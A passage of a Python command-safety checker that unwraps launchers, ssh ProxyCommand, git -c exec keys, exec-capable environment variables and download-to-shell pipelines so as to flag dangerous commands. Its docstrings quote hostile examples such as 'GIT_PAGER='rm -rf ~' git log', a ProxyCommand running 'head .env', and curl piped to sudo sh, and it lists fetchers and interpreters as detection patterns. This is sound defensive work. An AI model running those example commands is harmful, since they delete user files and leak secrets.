    "proxychains": ("f", frozenset(), 0),
    "proxychains4": ("f", frozenset(), 0),
    "fakeroot": ("lsib", frozenset({"--lib", "--faked"}), 0),
    "rlwrap": ("bCDefFgHlMOPqsStwz", frozenset(), 0),
    "xvfb-run": (
        "efnswp",
        frozenset({"--error-file", "--auth-file", "--server-num", "--server-args", "--wait", "--xauth-protocol"}),
        0,
    ),
    "dbus-run-session": ("", frozenset({"--config-file", "--dbus-daemon"}), 0),
    "systemd-inhibit": ("", frozenset({"--what", "--who", "--why", "--mode"}), 0),
    "ltrace": ("aADeFlnopsuwx", frozenset({"--align", "--output", "--library"}), 0),
    "valgrind": ("", frozenset(), 0),  # its options are --name=value
    "catchsegv": ("", frozenset(), 0),
    "npx": ("pcw", frozenset({"--package", "--call", "--workspace"}), 0),
}
#: ``uv run`` options taking a value (uv's global ones included: ``uv --directory x run cmd``).
_UV_RUN_SPEC = (
    "pwCPf",
    frozenset(
        {"--with", "--with-editable", "--with-requirements", "--python", "--package", "--extra", "--group"}
        | {"--only-group", "--no-group", "--env-file", "--index", "--default-index", "--index-url", "--find-links"}
        | {"--extra-index-url", "--directory", "--project", "--config-file", "--cache-dir", "--color", "--resolution"}
        | {
            "--prerelease",
            "--exclude-newer",
            "--link-mode",
            "--config-setting",
            "--upgrade-package",
            "--allow-insecure-host",
        }
        | {"--refresh-package", "--reinstall-package", "--python-platform", "--keyring-provider", "--index-strategy"}
    ),
    0,
)
#: screen's options taking a value (``-dmS name cmd``); ``-Logfile FILE`` is its one long-named one.
_SCREEN_VALUE = "cehpSTts"
#: bwrap options and how many words follow each (any other ``--name`` is a flag).
_BWRAP_ARITY = {
    **dict.fromkeys(
        ("--bind", "--bind-try", "--dev-bind", "--dev-bind-try", "--ro-bind", "--ro-bind-try", "--symlink")
        + ("--setenv", "--file", "--bind-data", "--ro-bind-data", "--chmod", "--bind-fd", "--ro-bind-fd"),
        2,
    ),
    **dict.fromkeys(
        ("--args", "--argv0", "--uid", "--gid", "--hostname", "--chdir", "--unsetenv", "--lock-file", "--sync-fd")
        + ("--remount-ro", "--exec-label", "--file-label", "--proc", "--dev", "--tmpfs", "--mqueue", "--dir")
        + ("--seccomp", "--add-seccomp-fd", "--block-fd", "--userns-block-fd", "--info-fd", "--json-status-fd")
        + ("--userns", "--userns2", "--pidns", "--cap-add", "--cap-drop", "--perms", "--size", "--overlay-src")
        + ("--tmp-overlay", "--ro-overlay"),
        1,
    ),
    "--overlay": 3,
}
#: tmux commands whose trailing arguments are a shell command, with their options taking a value (aliases too).
_TMUX_SHELL_COMMANDS = {
    **dict.fromkeys(("new-session", "new"), "cefFnstxy"),
    **dict.fromkeys(("new-window", "neww"), "ceFnt"),
    **dict.fromkeys(("split-window", "splitw"), "celtF"),
    **dict.fromkeys(("respawn-pane", "respawnp", "respawn-window", "respawnw"), "cet"),
    **dict.fromkeys(("run-shell", "run"), "cdt"),
    **dict.fromkeys(("display-popup", "popup"), "bcdehsStTwxy"),
    **dict.fromkeys(("pipe-pane", "pipep"), "t"),
    **dict.fromkeys(("if-shell", "if"), "t"),
}
#: tmux's global options taking a value; ``-c`` is a shell command.
_TMUX_GLOBAL_VALUE = "cfLST"
#: Shell-code options of the launchers: (short options, long options, other short options taking a value, other long
#: options taking a value, options may follow the operands as GNU getopt allows).
_CODE_OPTS: dict[str, tuple[str, frozenset[str], str, frozenset[str], bool]] = {
    "flock": ("c", frozenset({"--command"}), "wE", frozenset({"--wait", "--timeout", "--conflict-exit-code"}), True),
    "script": (
        "c",
        frozenset({"--command"}),
        "EIOBTmo",
        frozenset({"--echo", "--log-in", "--log-out", "--log-io", "--log-timing", "--logging-format"})
        | frozenset({"--output-limit"}),
        True,
    ),
    "runuser": (
        "c",
        frozenset({"--command", "--session-command"}),
        "ugGsw",
        frozenset({"--user", "--group", "--supp-group", "--shell", "--whitelist-environment"}),
        True,
    ),
    "npx": ("c", frozenset({"--call"}), "pw", frozenset({"--package", "--workspace"}), False),
}


def _option_values(argv: list[str], spec: tuple[str, frozenset[str], str, frozenset[str], bool]) -> list[str]:
    """The values ``argv`` (a launcher and its arguments) gives the options in ``spec`` (see _CODE_OPTS): ``-c CODE``,
    ``-qc CODE``, ``-cCODE``, ``--command CODE``, ``--command=CODE``, up to ``--``."""
    short, longs, value_short, value_long, permute = spec
    out: list[str] = []
    i = 1
    while i < len(argv):
        a = argv[i]
        if a == "--":
            break
        if a.startswith("--"):
            key, eq, value = a.partition("=")
            if (key in longs or key in value_long) and not eq:
                i += 1
                value = argv[i] if i < len(argv) else ""
            if key in longs:
                out.append(value)
        elif a.startswith("-") and len(a) > 1:
            for k, ch in enumerate(a[1:], 1):
                if ch in short or ch in value_short:
                    value = a[k + 1 :]
                    if not value:
                        i += 1
                        value = argv[i] if i < len(argv) else ""
                    if ch in short:
                        out.append(value)
                    break
        elif not permute:
            break
        i += 1
    return [v for v in out if v]


def _short_options(args: list[str], start: int, value: str) -> tuple[int, str]:
    """Where the operands start in ``args`` past the short options from ``start`` (``value`` lists those taking a
    value, glued on or the next word), and the flags seen."""
    i, flags = start, ""
    while i < len(args) and args[i].startswith("-") and len(args[i]) > 1:
        if args[i] == "--":
            return i + 1, flags
        for k, ch in enumerate(args[i][1:], 1):
            flags += ch
            if ch in value:
                i += 0 if args[i][k + 1 :] else 1
                break
        i += 1
    return i, flags


def _tmux_code(argv: list[str]) -> list[str]:
    """The shell code ``tmux`` runs: ``-c CODE`` and the shell command of ``new``, ``new-window``, ``split-window``,
    ``respawn-pane``, ``run-shell`` (not ``-C``), ``display-popup``, ``pipe-pane`` and ``if-shell`` (its first operand,
    not with ``-F``); the words of a command given as several are joined, as the shell would run them."""
    out = _option_values(argv, ("c", frozenset(), _TMUX_GLOBAL_VALUE.replace("c", ""), frozenset(), False))
    i, _ = _short_options(argv, 1, _TMUX_GLOBAL_VALUE)
    value = _TMUX_SHELL_COMMANDS.get(argv[i]) if i < len(argv) else None
    if value is None:
        return out
    k, flags = _short_options(argv, i + 1, value)
    rest = [w for w in argv[k:] if w not in (";", "\\;")]
    if argv[i] in ("if-shell", "if"):
        rest = [] if "F" in flags else rest[:1]
    if argv[i] in ("run-shell", "run") and "C" in flags:
        rest = []
    return [*out, " ".join(rest)] if rest else out


#: ast-grep's command is also ``sg``: its first word is one of these (or ``--pattern=``/``--lang=``), never a group.
_AST_GREP_FLAGS = frozenset({"-p", "--pattern", "-l", "--lang", "-r", "--rewrite", "-h", "--help", "-V", "--version"})
_AST_GREP_SUBS = frozenset({"run", "scan", "new", "test", "lsp", "completions"})


def _ast_grep(argv: list[str]) -> bool:
    """``argv`` (``sg ...``) is ast-grep, not shadow-utils ``sg GROUP [-c] CODE``: it starts with an ast-grep flag,
    or with an ast-grep subcommand followed by nothing or by an option other than ``-c``."""
    first = argv[1] if len(argv) > 1 else ""
    if first in _AST_GREP_FLAGS or first.startswith(("--pattern=", "--lang=")):
        return True
    nxt = argv[2] if len(argv) > 2 else ""
    return first in _AST_GREP_SUBS and (not nxt or (nxt.startswith("-") and nxt != "-c"))


def _launch_code(argv: list[str]) -> list[str]:
    """The shell code the launcher ``argv`` (its name a basename) runs with ``sh -c``: ``flock -c``, ``script -c``,
    ``runuser -c``, ``npx -c``, ``sg GROUP [-c] CODE``, ``entr -s CODE`` and tmux (see _tmux_code)."""
    if not argv:
        return []
    name = argv[0]
    if name in _CODE_OPTS:
        return _option_values(argv, _CODE_OPTS[name])
    if name == "tmux":
        return _tmux_code(argv)
    if name == "sg" and not _ast_grep(argv):
        rest = argv[2:] if argv[1:2] == ["-"] else argv[1:]
        rest = rest[2:] if rest[1:2] == ["-c"] else rest[1:]
        return [" ".join(rest)] if rest else []
    if name == "entr":
        i, flags = _short_options(argv, 1, "")
        return argv[i : i + 1] if "s" in flags else []
    return []


def _launched_argv(argv: list[str]) -> list[str] | None:
    """The command the launcher ``argv`` (its name a basename, see _LAUNCH_SPECS) runs from its arguments, or None
    (not a launcher, nothing to run, or shell code: see _launch_code). ``screen [-dmS name] cmd``, ``bwrap --bind / /
    cmd``, ``gdb --args cmd``, ``uv run cmd`` and ``entr cmd`` are read here too."""
    if not argv:
        return None
    name, args = argv[0], argv
    if _launch_code(argv):
        return None
    if name == "screen":
        i = 1
        while i < len(args) and args[i].startswith("-") and len(args[i]) > 1:
            a = args[i]
            if a in ("-ls", "-list", "-wipe", "-Q", "-v", "--version", "--help") or a.startswith("-X"):
                return None
            if a == "--":
                i += 1
                break
            k = next((j for j, ch in enumerate(a[1:], 1) if ch in _SCREEN_VALUE), 0)
            i += 2 if a == "-Logfile" or (k and not a[k + 1 :]) else 1
        return args[i:] or None
    if name == "bwrap":
        i = 1
        while i < len(args) and args[i].startswith("--"):
            if args[i] == "--":
                i += 1
                break
            i += 1 + _BWRAP_ARITY.get(args[i], 0)
        return args[i:] or None
    if name == "gdb":
        k = next((j for j, a in enumerate(args) if a in ("--args", "-args")), -1)
        return (args[k + 1 :] or None) if k > 0 else None
    if name == "entr":
        return args[_short_options(args, 1, "")[0] :] or None
    if name == "uv":
        words, i = _skip_wrapper_options(name, args, 1, _UV_RUN_SPEC)
        if words[i : i + 1] != ["run"]:
            return None
        args, name = words[i:], "uv-run"
    spec = _UV_RUN_SPEC if name == "uv-run" else _LAUNCH_SPECS.get(name)
    if spec is None:
        return None
    words, rest = _skip_wrapper_options(name, args, 1, spec)
    return words[rest:] or None


def ssh_command_value(value: str) -> str | None:
    """The command line in an ssh ``-o`` value whose keyword ends in ``Command``, else None."""
    m = _SSH_COMMAND_OPTION.match(value)
    return m.group(1) if m else None


#: rsync short options that take a value (``-e`` is the remote shell; the others only need skipping).
_RSYNC_VALUE_OPTS = "BefTM@"


def _rsync_shell_commands(args: list[str]) -> list[str]:
    """The remote-shell command lines of ``rsync -e CMD`` / ``-eCMD`` / ``-avze CMD`` / ``--rsh=CMD`` /
    ``--rsh CMD``: rsync runs them."""
    out: list[str] = []
    i = 0
    while i < len(args):
        a = args[i]
        i += 1
        if a == "--":
            break
        if a == "--rsh" and i < len(args):
            out.append(args[i])
            i += 1
        elif a.startswith("--rsh="):
            out.append(a.split("=", 1)[1])
        elif a.startswith("-") and not a.startswith("--"):
            for k, ch in enumerate(a[1:], 1):
                if ch in _RSYNC_VALUE_OPTS:
                    value = a[k + 1 :]
                    if not value and i < len(args):
                        value, i = args[i], i + 1
                    if ch == "e":
                        out.append(value)
                    break
    return out


def ssh_option_commands(name: str, args: list[str]) -> list[str]:
    """The command lines ``ssh``/``scp``/``sftp`` run from their ``-o XxxCommand`` options, glued
    (``-oProxyCommand=...``, ``-vo...``) or spaced, and the remote shell of ``rsync -e``/``--rsh`` (a command line
    too: ``rsync -e "ssh -oProxyCommand='head .env'"`` runs the inner command). ssh parses options after the host name
    too, so every argument is scanned."""
    if name == "rsync":
        return _rsync_shell_commands(args)
    short_val = SSH_VALUE_OPTS.get(name)
    out: list[str] = []
    i = 0
    while short_val and i < len(args):
        a = args[i]
        i += 1
        if a == "--":
            break
        if not a.startswith("-") or a.startswith("--"):
            continue
        for k, ch in enumerate(a[1:], 1):
            if ch in short_val:
                value = a[k + 1 :]
                if not value and i < len(args):
                    value, i = args[i], i + 1
                if ch == "o" and (command := ssh_command_value(value)) is not None:
                    out.append(command)
                break
    return out


#: git config keys (lower-cased) whose value git runs as a command line: ``git -c core.pager='...' log``,
#: ``git -c alias.x='!...' x``, ``git -c credential.helper='!...' fetch``.
_GIT_EXEC_KEYS = re.compile(
    r"core\.(?:fsmonitor|sshcommand|pager|editor|askpass|gitproxy)|sequence\.editor|gpg\.program|diff\.external"
    r"|credential\.helper|credential\..+\.helper|diff\..+\.(?:textconv|command)|merge\..+\.driver|gpg\..+\.program"
    r"|filter\..+\.(?:clean|smudge|process)|pager\..+|alias\..+"
)
#: Boolean config values run nothing: ``core.fsmonitor=true`` is git's own monitor, ``pager.log=false`` no pager.
_GIT_BOOL_VALUES = frozenset({"", "true", "false", "yes", "no", "on", "off", "1", "0"})


def _git_config_options(argv: list[str]) -> list[tuple[str, str, bool]]:
    """``(lower-cased key, value, from the environment)`` of git's own ``-c KEY=VALUE`` and ``--config-env[=]KEY=VAR``
    options, the ones before the subcommand."""
    out: list[tuple[str, str, bool]] = []
    i = 1
    while i < len(argv):
        a = argv[i]
        if a in ("-c", "--config-env") and i + 1 < len(argv):
            pair, env, i = argv[i + 1], a == "--config-env", i + 2
        elif a.startswith("--config-env="):
            pair, env, i = a.partition("=")[2], True, i + 1
        elif a in _GIT_VALUE_OPTS:
            i += 2
            continue
        elif a.startswith("-"):
            i += 1
            continue
        else:
            break
        key, _, value = pair.partition("=")
        out.append((key.lower(), value, env))
    return out


#: Options of text programs (_TEXT_PROGRAMS) that run a program: ``rg --pre PROG`` runs PROG on every file it
#: searches, ``rg --hostname-bin PROG`` runs PROG, ``man -P/--pager CMD`` and ``man -H/--html=BROWSER`` run a command.
_TEXT_EXEC_OPTS = {"rg": frozenset({"--pre", "--hostname-bin"}), "man": frozenset({"--pager", "--html"})}
#: man's short options taking a value: a cluster ends at one (``-aP less``: P's value is ``less``).
_MAN_VALUE_SHORTS = "CLmMSsepREXrPH"


def _text_exec_values(argv: list[str]) -> list[str]:
    """The values of the program-running options of ``rg``/``man`` (see _TEXT_EXEC_OPTS), glued or spaced; a bare
    ``man -H`` gives an empty value (it still runs $BROWSER)."""
    name = os.path.basename(argv[0]) if argv else ""
    opts = _TEXT_EXEC_OPTS.get(name, frozenset())
    out: list[str] = []
    i = 1
    while opts and i < len(argv):
        a = argv[i]
        i += 1
        if a == "--":
            break
        key, eq, value = a.partition("=")
        if key in opts:
            if not eq and key != "--html" and i < len(argv):
                value, i = argv[i], i + 1
            out.append(value)
        elif name == "man" and a.startswith("-") and not a.startswith("--"):
            k = next((j for j, ch in enumerate(a[1:], 1) if ch in _MAN_VALUE_SHORTS), 0)
            if k and a[k] in "PH":
                value = a[k + 1 :]
                if not value and a[k] == "P" and i < len(argv):
                    value, i = argv[i], i + 1
                out.append(value)
            elif k and not a[k + 1 :]:
                i += 1
    return out


def _git_options(words: list[str]) -> list[tuple[str, str, bool]]:
    """git's own ``-c``/``--config-env`` options (see _git_config_options) behind every word of ``words`` that names
    git, whatever runs it (``/usr/bin/git``, ``sudo -u git git``, ``flock L git``, ``xargs git``): a word that is no
    git run, such as the ``git`` of ``sudo -u git``, gives none or a key that runs nothing."""
    return [o for j, w in enumerate(words) if os.path.basename(w) == "git" for o in _git_config_options(words[j:])]


def _git_config_command(key: str, value: str) -> str | None:
    """The command line git runs for the config ``key`` (lower case) set to ``value``: None for a key that runs
    nothing (see _GIT_EXEC_KEYS) or a boolean value; the value with a leading ``!`` stripped, an ``alias.*`` value
    without one is a git command line."""
    if not _GIT_EXEC_KEYS.fullmatch(key) or value.lower() in _GIT_BOOL_VALUES:
        return None
    return "git " + value if key.startswith("alias.") and not value.startswith("!") else value.removeprefix("!")


#: Environment variables whose value a program runs as a command line: git's ssh, diff, pager, editor and askpass
#: programs, the pager of man and others, the editor of crontab and others, bash's PROMPT_COMMAND and the start-up
#: file of a non-interactive bash or sh (BASH_ENV, ENV: expanded by the shell, so ``$(...)`` in it runs).
_EXEC_ENV_VARS = frozenset(
    {
        *("GIT_SSH_COMMAND", "GIT_SSH", "GIT_EXTERNAL_DIFF", "GIT_PAGER", "GIT_EDITOR", "GIT_SEQUENCE_EDITOR"),
        *("GIT_ASKPASS", "SSH_ASKPASS", "PAGER", "MANPAGER", "EDITOR", "VISUAL", "PROMPT_COMMAND", "BASH_ENV", "ENV"),
    }
)


def exec_env_commands(words: list[str]) -> list[str]:
    """The command lines in the environment assignments of ``words`` (``GIT_PAGER='rm -rf ~' git log``, ``env
    EDITOR=... crontab -e``, ``export PAGER=...``): the value of an exec-capable variable (see _EXEC_ENV_VARS) and
    the value of a ``GIT_CONFIG_VALUE_<n>`` whose ``GIT_CONFIG_KEY_<n>`` runs a command (see _git_config_command)."""
    out: list[str] = []
    keys: dict[str, str] = {}
    values: dict[str, str] = {}
    for w in words:
        if not _is_assignment(w):
            continue
        name, _, value = w.partition("=")
        if name in _EXEC_ENV_VARS and value:
            out.append(value)
        elif name.startswith("GIT_CONFIG_KEY_"):
            keys[name.removeprefix("GIT_CONFIG_KEY_")] = value.lower()
        elif name.startswith("GIT_CONFIG_VALUE_"):
            values[name.removeprefix("GIT_CONFIG_VALUE_")] = value
    commands = (_git_config_command(keys[n], v) for n, v in values.items() if n in keys)
    return out + [c for c in commands if c]


def exec_option_commands(words: list[str]) -> list[str]:
    """The command lines run from options of the command ``words``: git's ``-c KEY=VALUE`` with an
    exec-capable key (see _GIT_EXEC_KEYS; the value with a leading ``!`` stripped, an ``alias.*`` value without one
    is a git command line, a boolean value runs nothing) and ``man -P``/``--pager``/``-H``/``--html``."""
    argv = _command_argv(words)
    if argv[:1] == ["man"]:
        return [v for v in _text_exec_values(argv) if v]
    commands = (_git_config_command(key, value) for key, value, env in _git_options(words) if not env)
    return [c for c in commands if c]


def _exec_option_check(words: list[str], argv: list[str]) -> str | None:
    """``git --config-env KEY=VAR`` with an exec-capable key (the command is in the environment, unread here) and
    ``rg --pre PROG``/``--hostname-bin PROG`` with PROG a program the run checks refuse, a shell or an interpreter
    (``rg --pre rm x ~`` deletes every file it searches, ``rg --pre sh`` runs each one as a script)."""
    if any(env and _GIT_EXEC_KEYS.fullmatch(key) for key, _, env in _git_options(words)):
        return "git-config-env-command"
    if argv[:1] != ["rg"]:
        return None
    for value in _text_exec_values(argv):
        prog = os.path.basename(value)
        if prog in _RUN_PROGRAMS or prog in _SHELLS or prog.startswith("mkfs") or _is_interpreter(prog):
            return "rg-pre-command"
    return None


def _env_long_option(key: str) -> str:
    """The env long option ``key`` names: itself, or the one option it is an unambiguous prefix of."""
    if key in _ENV_LONG_OPTS:
        return key
    hits = [opt for opt in _ENV_LONG_OPTS if opt.startswith(key)]
    return hits[0] if len(hits) == 1 else key


def _skip_wrapper_options(
    name: str,
    args: list[str],
    start: int,
    spec: tuple[str, frozenset[str], int],
    reads: list[str] | None = None,
    chdirs: list[str] | None = None,
    replaces: list[str] | None = None,
) -> tuple[list[str], int]:
    """Where the wrapped command starts in ``args`` when the wrapper's own options (and its ``positionals``) start at
    ``start`` (past the end when there is none), and the words that index is in: ``args`` itself, or a new list when an
    ``env -S`` string put its words in (``args`` is never changed, and not copied otherwise, so a chain of wrappers
    costs time linear in its words). ``env -S STRING`` / ``--split-string=STRING`` is read the way GNU env reads it:
    the words of STRING take the option's place and are parsed in turn as env's own options, assignments and command,
    so ``env -S '-u PATH'`` is ``env -u PATH`` (nothing to run: it prints the environment) and ``env -S 'X=1 make'
    test`` runs ``make test``."""
    short_val, long_val, positionals = spec
    read_short, read_long = _WRAPPER_READ_OPTS.get(name, ("", frozenset()))
    chdir_short, chdir_long = _WRAPPER_CHDIR_OPTS.get(name, ("", frozenset()))
    i = start
    while i < len(args):
        a = args[i]
        if a == "--":
            i += 1
            break
        if name == "env" and (a == "-" or _is_assignment(a)):
            i += 1
            continue
        split: list[str] = []  # env -S: the words that take the option's place
        if a.startswith("--"):
            key, eq, value = a.partition("=")
            if name == "env":
                key = _env_long_option(key)
            if key in long_val and not eq:
                i += 1
                value = args[i] if i < len(args) else ""
            if name == "env" and key == "--split-string":
                split = _tokens(value)
            if key in read_long and value and reads is not None:
                reads.append(value)
            if key in chdir_long and value and chdirs is not None:
                chdirs.append(value)
            # getopt takes any unambiguous prefix: ``--r`` is enough
            if name == "xargs" and replaces is not None and len(key) >= 3 and "--replace".startswith(key):
                replaces.append(value or _XARGS_REPLACE)
        elif a.startswith("-") and len(a) > 1:
            for k, ch in enumerate(a[1:], 1):
                if name == "xargs" and ch == "i":  # ``-i[STRING]``: the string is glued on, ``{}`` without one
                    if replaces is not None:
                        replaces.append(a[k + 1 :] or _XARGS_REPLACE)
                    break
                if ch in short_val:
                    value = a[k + 1 :]
                    if not value:
                        i += 1
                        value = args[i] if i < len(args) else ""
                    if name == "env" and ch == "S":
                        split = _tokens(value)
                    if ch in read_short and value and reads is not None:
                        reads.append(value)
                    if ch in chdir_short and value and chdirs is not None:
                        chdirs.append(value)
                    if name == "xargs" and ch == "I" and value and replaces is not None:
                        replaces.append(value)
                    break
        else:
            break
        i += 1
        if split:  # STRING's words are never longer than STRING, so this ends
            args = [*args[:i], *split, *args[i:]]
    return args, i + positionals


def normalize_argv(
    tokens: list[str],
    reads: list[str] | None = None,
    chdirs: list[str] | None = None,
    replaces: list[str] | None = None,
) -> list[str]:
    """The command that really runs: leading ``VAR=x`` assignments and wrappers (sudo, env, nice, timeout, xargs,
    ...) with their options dropped, ``eval`` arguments re-split, git's global options (``-C dir``, ``-c k=v``, ...)
    removed and argv0 reduced to its basename. A wrapper with nothing left to run is itself the command (``env``).
    ``reads`` collects the files a dropped wrapper option reads (``xargs -a FILE``, see _WRAPPER_READ_OPTS);
    ``chdirs`` the directories a dropped option runs the command in (``env -C DIR``, ``sudo -D DIR``, ``git -C DIR``),
    ``replaces`` the strings ``xargs -I``/``-i``/``--replace`` swaps for its input in the command it runs.
    """
    argv = list(tokens)
    # the words are walked with an index (argv[s] is the next one to read), not copied once per wrapper or eval, so a
    # chain of thousands of them costs time linear in its length. eval re-splits its words only from the first one a
    # re-split can change (whitespace, a quote, a backslash, an empty word): the plain words before it come back as they
    # are. argv[s + 1 : plain] are known to be plain, argv[fixed:] to come back unchanged from a re-split.
    s, plain, fixed = 0, 0, len(argv) + 1
    # every round drops at least a wrapper name, or turns an env -S string into its (shorter) words
    for _ in range(sum(len(t) + 1 for t in tokens) + 1):
        while s < len(argv) and _is_assignment(argv[s]):
            s += 1
        if s >= len(argv):
            return []
        name = os.path.basename(argv[s]) or argv[s]
        if name == "eval" and s + 1 < len(argv):
            k = max(s + 1, plain)
            while k < len(argv) and k < fixed and argv[k] and not _RESPLIT_CHANGES.search(argv[k]):
                k += 1
            plain = k
            if k < len(argv) and k < fixed:
                tail = _tokens(" ".join(argv[k:]))
                if tail == argv[k:]:
                    fixed = k
                else:
                    argv = [*argv[:k], *tail]
                    fixed = len(argv) + 1
            s += 1
            continue
        if name == "git":
            i = s + 1
            while i < len(argv) and argv[i].startswith("-"):
                if argv[i] == "-C" and chdirs is not None and i + 1 < len(argv):
                    chdirs.append(argv[i + 1])
                i += 2 if argv[i] in _GIT_VALUE_OPTS else 1
            return [name, *argv[i:]]
        spec = _WRAPPER_SPECS.get(name)
        if spec is None:
            return [name, *argv[s + 1 :]]
        words, rest = _skip_wrapper_options(name, argv, s + 1, spec, reads, chdirs, replaces)
        if rest >= len(words):
            return [name, *argv[s + 1 :]]
        if words is not argv:  # an env -S string put its words in: the words after them moved
            argv, plain, fixed = words, rest, len(words) + 1
        s = rest
    return argv[s:]


#: A character that makes eval's re-split of a word give something other than the word: shlex's whitespace, quotes
#: and escape character.
_RESPLIT_CHANGES = re.compile(r"[ \t\r\n'\"\\]")


#: Commands that download content, and commands that run what they are fed as code.
_FETCHERS = frozenset({"curl", "wget", "aria2c", "http", "https", "xh", "xhs", "fetch"})
_INTERPRETERS = frozenset(
    {"sh", "bash", "zsh", "dash", "ksh", "fish", "node", "perl", "ruby", "php", "deno", "bun", "source", ".", "eval"}
)


def _is_interpreter(name: str) -> bool:
    return name in _INTERPRETERS or name.startswith("python")


#: Paths that name the process's own stdin as a script operand.
_STDIN_PATHS = frozenset({"-", "/dev/stdin", "/dev/fd/0", "/proc/self/fd/0"})
_SHELLS = frozenset({"sh", "bash", "zsh", "dash", "ksh", "fish"})
#: Per interpreter family: (short options whose argument is the code: stdin is then data, short options taking a value,
#: long options whose argument is the code, long options taking a value).
_STDIN_SPECS: dict[str, tuple[str, str, frozenset[str], frozenset[str]]] = {
    "shell": ("c", "oO", frozenset({"--command"}), frozenset({"--rcfile", "--init-file", "--init-command"})),
    "python": ("cm", "WX", frozenset(), frozenset({"--check-hash-based-pycs"})),
    "node": ("ep", "r", frozenset({"--eval", "--print"}), frozenset({"--require", "--import", "--loader"})),
    "perl": ("eE", "IMm", frozenset(), frozenset()),
    "ruby": ("eE", "rICEx", frozenset(), frozenset()),
    "php": ("rRBEF", "cdz", frozenset(), frozenset()),
    "lua": ("e", "l", frozenset(), frozenset()),
    "luajit": ("e", "lbj", frozenset(), frozenset()),
    "tclsh": ("", "", frozenset(), frozenset()),
}


def _stdin_family(name: str) -> str | None:
    if name in _SHELLS:
        return "shell"
    if name.startswith("python"):
        return "python"
    return name if name in _STDIN_SPECS else None


def _runs_stdin_as_code(argv: list[str]) -> bool:
    """The interpreter in ``argv`` executes what arrives on stdin as code: a shell with no script operand or with
    ``-s``, an interpreter with no script operand or with ``-``. ``python3 -m json.tool``, ``node -e ...`` or a script
    file read stdin as data. Unknown spellings (deno, bun, source, eval) count as code."""
    name = argv[0] if argv else ""
    family = _stdin_family(name)
    if family is None:
        return _is_interpreter(name)
    code_short, value_short, code_long, value_long = _STDIN_SPECS[family]
    args = argv[1:]
    i = 0
    while i < len(args):
        a = args[i]
        if a in _STDIN_PATHS:
            return True
        if a == "--":
            return i + 1 >= len(args) or args[i + 1] in _STDIN_PATHS
        if a.startswith("--"):
            key, eq, _ = a.partition("=")
            if key in code_long:
                return False
            i += 2 if key in value_long and not eq else 1
            continue
        if a.startswith("-") or (family == "shell" and a.startswith("+") and len(a) > 1):
            skip = 1
            for k, ch in enumerate(a[1:], 1):
                if family == "shell" and ch == "s" and a[0] == "-":
                    return True
                if ch in code_short:
                    return False
                if ch in value_short:
                    skip += 0 if a[k + 1 :] else 1
                    break
            i += skip
            continue
        return False  # a script file operand: stdin is its input
    return True  # no script operand: the interpreter reads its program from stdin


def _pipeline_check(pipelines: list[list[str]]) -> str | None:
    """A download fed into a later stage of the same pipeline that runs stdin as code (``curl x | sudo -n sh``,
    ``curl x | python3 -``); ``curl x | python3 -m json.tool`` only reads it."""
    for stages in pipelines:
        fetched = False
        for stage in stages:
            argv = _command_argv(_tokens(stage))
            name = argv[0] if argv else ""
            if fetched and _is_interpreter(name) and _runs_stdin_as_code(argv):
                return "pipe-to-shell"
            if fetched and _xargs_runs_input_as_code(_tokens(stage)):
                return "pipe-to-shell"
            fetched = fetched or name in _FETCHERS
    return None


def _piped_text_code(stages: list[str]) -> list[tuple[str, str]]:
    """``(text, stage)`` for each ``echo``/``printf`` stage of the pipeline ``stages`` whose output a later stage runs
    as shell code (``echo 'rm -rf ~' | sh``, ``printf ... | bash -s``): the printed text is a command line."""
    out: list[tuple[str, str]] = []
    for j, stage in enumerate(stages[:-1]):
        argv = _command_argv(_tokens(stage))
        if argv[:1] not in (["echo"], ["printf"]):
            continue
        later = [_command_argv(_tokens(s)) for s in stages[j + 1 :]]
        schedule = next((n for a in later if (n := _schedules_stdin(a))), "")
        if not schedule and not any(a and a[0] in _SHELLS and _runs_stdin_as_code(a) for a in later):
            continue
        args = argv[1:]
        while argv[0] == "echo" and args and args[0] in ("-n", "-e", "-E", "-ne", "-en"):
            args = args[1:]
        text = " ".join(args)
        if schedule == "crontab":
            text = "\n".join(_CRONTAB_SCHEDULE.sub("", line, count=1) for line in text.splitlines())
        if text.strip():
            out.append((text, stage))
    return out


#: The schedule of a crontab line: ``@reboot`` and the like, or five time fields.
_CRONTAB_SCHEDULE = re.compile(r"^\s*(?:@\w+|(?:\S+\s+){4}\S+)\s+")


def _schedules_stdin(argv: list[str]) -> str:
    """``at``/``batch`` (no listing option, no ``-f`` or ``-f /dev/stdin``) or ``crontab`` reading stdin (``-``,
    ``/dev/stdin`` or no file operand, no ``-l``/``-r``/``-e``...): each runs its stdin as shell code later (``echo
    'rm -rf ~' | at now``). Returns the program name, or "" when stdin is not run."""
    name = os.path.basename(argv[0]) if argv else ""
    args = argv[1:]
    if name in ("at", "batch"):
        for k, a in enumerate(args):
            if a.startswith("-f"):
                path = a[2:] or (args[k + 1] if k + 1 < len(args) else "")
                return name if path in _STDIN_PATHS else ""
        opts = [a for a in args if a.startswith("-") and a != "-"]
        return "" if any(ch in "ldrc" for o in opts for ch in o[1:]) else name
    if name != "crontab":
        return ""
    operands: list[str] = []
    skip = False
    for a in args:
        if skip:
            skip = False
        elif a in ("-u", "-n"):
            skip = True
        elif a.startswith("-") and a != "-":
            if any(ch in "lreTVc" for ch in a[1:]):
                return ""
        else:
            operands.append(a)
    return name if not operands or operands[-1] in _STDIN_PATHS else ""


def _xargs_runs_input_as_code(words: list[str]) -> bool:
    """``xargs sh -c`` with no script after the -c: xargs hands the piped text to the shell as the program."""
    words = _strip_wrappers(words)
    if not words or os.path.basename(words[0]) != "xargs":
        return False
    placeholders = {"{}"}  # what xargs swaps for each input item: {} with -I{} / -i, or the word -I names
    for i, w in enumerate(words[1:], 1):
        if w == "-I" and i + 1 < len(words):
            placeholders.add(words[i + 1])
        elif w.startswith("-I") and len(w) > 2:
            placeholders.add(w[2:])
        elif w.startswith("--replace="):
            placeholders.add(w.partition("=")[2])
        if _is_interpreter(os.path.basename(w)):
            tail = words[i + 1 :]
            flag = next(  # -c (shells), -e / -E (perl, ruby, node), -r (php), or the long forms
                (
                    j
                    for j, a in enumerate(tail)
                    if (a.startswith("-") and not a.startswith("--") and a[-1] in "ceEr")
                    or a in ("--eval", "--print", "--command")
                ),
                None,
            )
            if flag is None:
                return False
            script = tail[flag + 1] if flag + 1 < len(tail) else None
            # no script of its own, or one that runs the input (`{}`, `eval {}`, `$0`): the input is the program.
            # (This only runs for a pipeline that downloaded: `ls | xargs -I{} sh -c 'mv {} {}.bak'` never gets here.)
            return script is None or any(p in script for p in placeholders) or bool(re.search(r"\$0\b", script))
    return False


def _fetch_run_check(argv: list[str], payloads: list[str]) -> str | None:
